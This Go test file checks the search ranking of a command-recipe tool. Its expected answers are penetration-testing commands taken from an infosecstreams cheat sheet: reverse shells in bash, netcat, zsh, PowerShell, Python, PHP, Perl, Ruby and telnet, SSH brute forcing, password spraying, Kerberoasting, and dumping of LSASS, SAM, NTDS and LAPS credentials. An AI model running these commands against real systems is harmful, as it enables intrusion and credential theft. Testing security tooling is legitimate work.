package recipes

import (
	"testing"

	"github.com/chapmanjacobd/how/internal/index"
	"github.com/chapmanjacobd/how/internal/search"
)

// TestInfosecstreamsCheatSheetsRecipeTricksRank covers the netcat, web
// discovery, port scanning, NetExec, credential-access, and reverse-shell
// commands harvested from infosecstreams/cheat.sheets. Queries are written the
// way a reader would ask for the operation, not as the recipe description.
func TestInfosecstreamsCheatSheetsRecipeTricksRank(t *testing.T) {
	entries, err := Load()
	if err != nil {
		t.Fatal(err)
	}

	tests := []struct {
		name     string
		platform string
		shell    string
		query    string
		want     string
	}{
		{
			name:     "interface-ipv4-address",
			platform: "linux",
			shell:    "bash",
			query:    "show the IPv4 address assigned to a network interface",
			want:     `ip -br addr show dev {{interface}} | awk '{print $3}' | cut -d/ -f1`,
		},
		{
			name:     "bash-dev-tcp-reverse-shell",
			platform: "linux",
			shell:    "bash",
			query:    "start an interactive bash reverse shell over /dev/tcp",
			want:     `bash -c 'exec /bin/bash -i &>/dev/tcp/{{local_ip}}/{{port}} <&1'`,
		},
		{
			name:     "outbound-netcat-fifo-reverse-shell",
			platform: "linux",
			shell:    "bash",
			query:    "connect back with an outbound FIFO-backed netcat reverse shell",
			want:     `rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc {{local_ip}} {{port}} > /tmp/f`,
		},
		{
			name:     "gobuster-directory-transcript",
			platform: "linux",
			shell:    "bash",
			query:    "brute-force web paths with gobuster and save the transcript under a directory-specific filename",
			want:     `gobuster dir -u {{url}} -w {{wordlist}} -t 15 | tee "{{host}}.$(basename "$PWD").gobuster.txt"`,
		},
		{
			name:     "gobuster-extension-transcript",
			platform: "linux",
			shell:    "bash",
			query:    "brute-force web paths with gobuster using a comma-separated extension list and save an extension-specific transcript",
			want:     `gobuster dir -u {{url}} -w {{wordlist}} -t 15 -x {{extensions}} | tee "{{host}}.$(basename "$PWD").gobuster-extended.txt"`,
		},
		{
			name:     "feroxbuster-recursive-collect",
			platform: "linux",
			shell:    "bash",
			query:    "feroxbuster recursive scan that collects backups, extensions, and response words",
			want:     `feroxbuster --auto-tune --collect-backups --collect-extensions --collect-words --scan-limit 3 -u {{url}} -w {{wordlist}}`,
		},
		{
			name:     "wfuzz-numeric-post-range",
			platform: "linux",
			shell:    "bash",
			query:    "fuzz a numeric HTTP POST parameter range with wfuzz and colored output",
			want:     `wfuzz -c -z range,{{min}}-{{max}} -d "{{params}}" -X POST -u {{target}}`,
		},
		{
			name:     "hydra-user-list-static-password-ssh",
			platform: "linux",
			shell:    "bash",
			query:    "hydra try one password against a user list over SSH with 16 tasks",
			want:     `hydra -L {{users_file}} -p {{password}} -t 16 {{host}} ssh`,
		},
		{
			name:     "nmap-verbose-service-scan-output",
			platform: "linux",
			shell:    "bash",
			query:    "nmap run a verbose SYN service and default-script scan and save normal output",
			want:     `sudo nmap -p {{ports}} -sS -sV -sC -v -oN "{{host}}.$(basename "$PWD").nmap.txt" {{host}}`,
		},
		{
			name:     "nmap-vuln-script-scan",
			platform: "linux",
			shell:    "bash",
			query:    "nmap add the vulnerability script category to a verbose SYN service scan",
			want:     `sudo nmap -p {{ports}} -sS -sV -sC -v --script=vuln -oN "{{host}}.$(basename "$PWD").nmap.txt" {{host}}`,
		},
		{
			name:     "rustscan-nmap-handoff",
			platform: "linux",
			shell:    "bash",
			query:    "rustscan scan all ports and hand the open ports to nmap for SYN version and default-script detection",
			want:     `sudo rustscan -b 8192 -u 16384 -a {{host}} -- -sS -sV -sC -oN "{{host}}.$(basename "$PWD").nmap.txt"`,
		},
		{
			name:     "rustscan-timeout-retries",
			platform: "linux",
			shell:    "bash",
			query:    "rustscan retry the pass with a longer timeout and two tries before the nmap handoff",
			want:     `sudo rustscan -t 3000 --tries 2 -b 8192 -u 16384 -a {{host}} -- -sS -sV -sC -oN "{{host}}.$(basename "$PWD").nmap.txt"`,
		},
		{
			name:     "nxc-smb-connectivity-check",
			platform: "linux",
			shell:    "bash",
			query:    "nxc check SMB connectivity and print the host information before trying credentials",
			want:     `nxc smb {{host}}`,
		},
		{
			name:     "nxc-smb-null-shares",
			platform: "linux",
			shell:    "bash",
			query:    "nxc list SMB shares with a NULL session",
			want:     `nxc smb {{host}} -u '' -p '' --shares`,
		},
		{
			name:     "nxc-smb-authenticated-users",
			platform: "linux",
			shell:    "bash",
			query:    "nxc enumerate domain users over SMB with authenticated credentials",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} --users`,
		},
		{
			name:     "nxc-ldap-authenticated-users",
			platform: "linux",
			shell:    "bash",
			query:    "nxc enumerate users over LDAP when SMB user enumeration is blocked",
			want:     `nxc ldap {{host}} -u {{username}} -p {{password}} --users`,
		},
		{
			name:     "nxc-ldap-authenticated-groups",
			platform: "linux",
			shell:    "bash",
			query:    "nxc enumerate domain groups over LDAP with authenticated credentials",
			want:     `nxc ldap {{host}} -u {{username}} -p {{password}} --groups`,
		},
		{
			name:     "nxc-smb-password-policy",
			platform: "linux",
			shell:    "bash",
			query:    "nxc read the domain password policy to find the lockout threshold",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} --pass-pol`,
		},
		{
			name:     "nxc-smb-logged-on-users",
			platform: "linux",
			shell:    "bash",
			query:    "nxc list users currently logged on to the target over SMB",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} --loggedon-users`,
		},
		{
			name:     "nxc-smb-rid-brute",
			platform: "linux",
			shell:    "bash",
			query:    "nxc brute-force RIDs up to 10000 to enumerate users and save the result to a log file",
			want:     `nxc smb {{host}} -u guest -p '' --rid-brute 10000 --log rid-brute.txt`,
		},
		{
			name:     "nxc-ldap-user-descriptions",
			platform: "linux",
			shell:    "bash",
			query:    "nxc read user descriptions over LDAP for role hints and passwords left by administrators",
			want:     `nxc ldap {{host}} -u {{username}} -p {{password}} -M get-desc-users`,
		},
		{
			name:     "nxc-smb-spider-plus",
			platform: "linux",
			shell:    "bash",
			query:    "nxc spider SMB shares with the spider_plus module and list the files it finds",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} -M spider_plus`,
		},
		{
			name:     "nxc-smb-spider-plus-download",
			platform: "linux",
			shell:    "bash",
			query:    "nxc spider SMB shares and download every discovered file into the current directory",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} -M spider_plus -o DOWNLOAD_FLAG=true OUTPUT_FOLDER=.`,
		},
		{
			name:     "nxc-smb-put-file",
			platform: "linux",
			shell:    "bash",
			query:    "nxc upload a local file to a remote SMB path",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} --put-file {{local_file}} {{remote_file}}`,
		},
		{
			name:     "nxc-smb-get-file",
			platform: "linux",
			shell:    "bash",
			query:    "nxc download a remote SMB file to a local path",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} --get-file {{remote_file}} {{local_file}}`,
		},
		{
			name:     "nxc-smb-relay-list",
			platform: "linux",
			shell:    "bash",
			query:    "nxc write the hosts that do not require SMB signing to a relay target list",
			want:     `nxc smb {{host}} --gen-relay-list {{relay_file}}`,
		},
		{
			name:     "nxc-smb-spray-no-bruteforce",
			platform: "linux",
			shell:    "bash",
			query:    "nxc smb password spray with continue-on-success and no-bruteforce",
			want:     `nxc smb {{host}} -u {{users_file}} -p {{passwords_file}} --continue-on-success --no-bruteforce`,
		},
		{
			name:     "nxc-ldap-anonymous-query",
			platform: "linux",
			shell:    "bash",
			query:    "nxc run an anonymous LDAP query for all directory entries",
			want:     `nxc ldap {{host}} -u '' -p '' --query "(objectclass=*)" ""`,
		},
		{
			name:     "ldapsearch-unwrapped-simple-bind",
			platform: "linux",
			shell:    "bash",
			query:    "ldapsearch query LDAP with simple bind, unwrapped LDIF output, and an explicit base DN",
			want:     `ldapsearch -o ldif_wrap=no -xLLLH ldap://{{host}} -D '{{domain}}\{{username}}' -w '{{password}}' -b "{{base_dn}}" '(samaccountname={{username}})'`,
		},
		{
			name:     "nxc-ldap-kerberoasting",
			platform: "linux",
			shell:    "bash",
			query:    "nxc request and save Kerberoastable SPN hashes with an explicit KDC",
			want:     `nxc ldap {{host}} -u {{username}} -p {{password}} --kerberoasting {{output_file}} --kdcHost {{dc_host}}`,
		},
		{
			name:     "getuserspns-target-domain",
			platform: "linux",
			shell:    "bash",
			query:    "GetUserSPNs.py enumerate SPNs for a list of users against an explicit target domain",
			want:     `GetUserSPNs.py -usersfile {{users_file}} -no-pass -dc-ip {{dc_ip}} -dc-host {{dc_host}} {{domain}} -target-domain {{target_domain}}`,
		},
		{
			name:     "nxc-smb-sam-lsa-dpapi",
			platform: "linux",
			shell:    "bash",
			query:    "nxc dump the SAM database, LSA secrets, and DPAPI data in one pass",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} --sam --lsa --dpapi`,
		},
		{
			name:     "nxc-smb-lsassy-comsvcs",
			platform: "linux",
			shell:    "bash",
			query:    "nxc dump LSASS with the comsvcs stealth method through the lsassy module",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} -M lsassy -o METHOD=comsvcs_stealth`,
		},
		{
			name:     "nxc-smb-ntds-dcsync",
			platform: "linux",
			shell:    "bash",
			query:    "nxc DCSync the NTDS database with domain credentials",
			want:     `nxc smb {{host}} -d {{domain}} -u {{username}} -p {{password}} --ntds`,
		},
		{
			name:     "nxc-smb-gpp-password",
			platform: "linux",
			shell:    "bash",
			query:    "nxc decrypt passwords stored in a Group Policy Preferences Groups.xml file",
			want:     `nxc smb {{host}} -u '' -p '' -M gpp_password`,
		},
		{
			name:     "nxc-smb-gpp-autologin",
			platform: "linux",
			shell:    "bash",
			query:    "nxc recover autologin credentials from a Group Policy Preferences Registry.xml file",
			want:     `nxc smb {{host}} -u '' -p '' -M gpp_autologin`,
		},
		{
			name:     "nxc-smb-laps",
			platform: "linux",
			shell:    "bash",
			query:    "nxc read LAPS local administrator passwords over SMB",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} --laps`,
		},
		{
			name:     "nxc-smb-msol",
			platform: "linux",
			shell:    "bash",
			query:    "nxc dump the MSOL account used by Entra Connect so it can DCSync",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} -M msol`,
		},
		{
			name:     "nxc-mssql-local-auth-port",
			platform: "linux",
			shell:    "bash",
			query:    "nxc check MSSQL authentication on a non-default port with local auth",
			want:     `nxc mssql {{host}} -u {{username}} -p {{password}} --local-auth --port 1434`,
		},
		{
			name:     "nxc-mssql-privesc-module",
			platform: "linux",
			shell:    "bash",
			query:    "nxc run the MSSQL privilege-escalation module",
			want:     `nxc mssql {{host}} -u {{username}} -p {{password}} -M mssql_priv -o ACTION=privesc`,
		},
		{
			name:     "zsh-net-tcp-reverse-shell",
			platform: "linux",
			shell:    "zsh",
			query:    "start a zsh reverse shell through the zsh/net/tcp module",
			want:     `zsh -c 'zmodload zsh/net/tcp && ztcp {{local_ip}} {{port}} && zsh >&$REPLY 2>&$REPLY 0>&$REPLY'`,
		},
		{
			name:     "powershell-tcp-reverse-shell",
			platform: "windows",
			shell:    "powershell",
			query:    "start a PowerShell TCP reverse shell without loading the user profile",
			want:     `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('{{local_ip}}',{{port}});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
		},
		{
			name:     "python-pty-reverse-shell",
			platform: "linux",
			shell:    "bash",
			query:    "start a PTY reverse shell with python",
			want:     `python -c 'import os,pty,socket;s=socket.socket();s.connect(("{{local_ip}}",int("{{port}}")));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'`,
		},
		{
			name:     "php-fsockopen-reverse-shell",
			platform: "linux",
			shell:    "bash",
			query:    "start a reverse shell with php using fsockopen",
			want:     `php -r '$sock=fsockopen("{{local_ip}}","{{port}}");exec("/bin/bash -i <&3 >&3 2>&3");'`,
		},
		{
			name:     "perl-socket-reverse-shell",
			platform: "linux",
			shell:    "bash",
			query:    "start a socket reverse shell with perl",
			want:     `perl -e 'use Socket;$i="{{local_ip}}";$p={{port}};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");};'`,
		},
		{
			name:     "ruby-reverse-shell",
			platform: "linux",
			shell:    "bash",
			query:    "start a reverse shell with ruby that executes each received line and returns the output",
			want:     `ruby -rsocket -e 'exit if fork;c=TCPSocket.new("{{local_ip}}","{{port}}");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`,
		},
		{
			name:     "telnet-fifo-reverse-shell",
			platform: "linux",
			shell:    "bash",
			query:    "start a reverse shell with telnet through a temporary FIFO",
			want:     `TF=$(mktemp -u); mkfifo "$TF" && telnet {{local_ip}} {{port}} 0<"$TF" | /bin/bash 1>"$TF"`,
		},
		{
			name:     "interactive-tty-upgrade",
			platform: "linux",
			shell:    "posix",
			query:    "upgrade a reverse shell to an interactive TTY",
			want:     `stty raw -echo; (echo 'python3 -c "import pty;pty.spawn(\"/bin/bash\")"'; echo "stty $(stty -a | awk -F ';' '{print $2 $3}' | head -n 1)"; echo reset; echo id; cat) | nc -lvnp {{port}} && reset`,
		},
		{
			name:     "nxc-smb-spooler-check",
			platform: "linux",
			shell:    "bash",
			query:    "nxc check whether the Print Spooler service is exposed",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} -M spooler`,
		},
		{
			name:     "nxc-smb-webdav-check",
			platform: "linux",
			shell:    "bash",
			query:    "nxc check whether the WebDAV service is exposed",
			want:     `nxc smb {{host}} -u {{username}} -p {{password}} -M webdav`,
		},
		{
			name:     "nxc-ldap-daclread-target",
			platform: "linux",
			shell:    "bash",
			query:    "nxc read all ACEs for a target user with the daclread module",
			want:     `nxc ldap {{dc_host}} -u {{username}} -p {{password}} --kdcHost {{dc_host}} -M daclread -o TARGET={{target_user}} ACTION=read`,
		},
		{
			name:     "nxc-ldap-daclread-principal",
			platform: "linux",
			shell:    "bash",
			query:    "nxc read the rights a principal has over a target user with daclread",
			want:     `nxc ldap {{dc_host}} -u {{username}} -p {{password}} --kdcHost {{dc_host}} -M daclread -o TARGET={{target_user}} ACTION=read PRINCIPAL={{principal_user}}`,
		},
		{
			name:     "nxc-ldap-daclread-dcsync-rights",
			platform: "linux",
			shell:    "bash",
			query:    "nxc find principals with DCSync rights on the domain using daclread",
			want:     `nxc ldap {{dc_host}} -u {{username}} -p {{password}} --kdcHost {{dc_host}} -M daclread -o TARGET_DN="{{base_dn}}" ACTION=read RIGHTS=DCSync`,
		},
		{
			name:     "nxc-ldap-domain-trusts",
			platform: "linux",
			shell:    "bash",
			query:    "nxc list domain controllers and enumerate domain trusts",
			want:     `nxc ldap {{host}} -u {{username}} -p {{password}} --dc-list`,
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := search.New(&index.Index{Entries: entries}, nil, tt.platform, tt.shell)
			results := s.Search(tt.query, 1)
			if len(results) == 0 {
				t.Fatalf("Search(%q) returned no results", tt.query)
			}
			if got := results[0].Entry.Command; got != tt.want {
				t.Errorf("Search(%q) top = %q, want %q", tt.query, got, tt.want)
			}
		})
	}
}
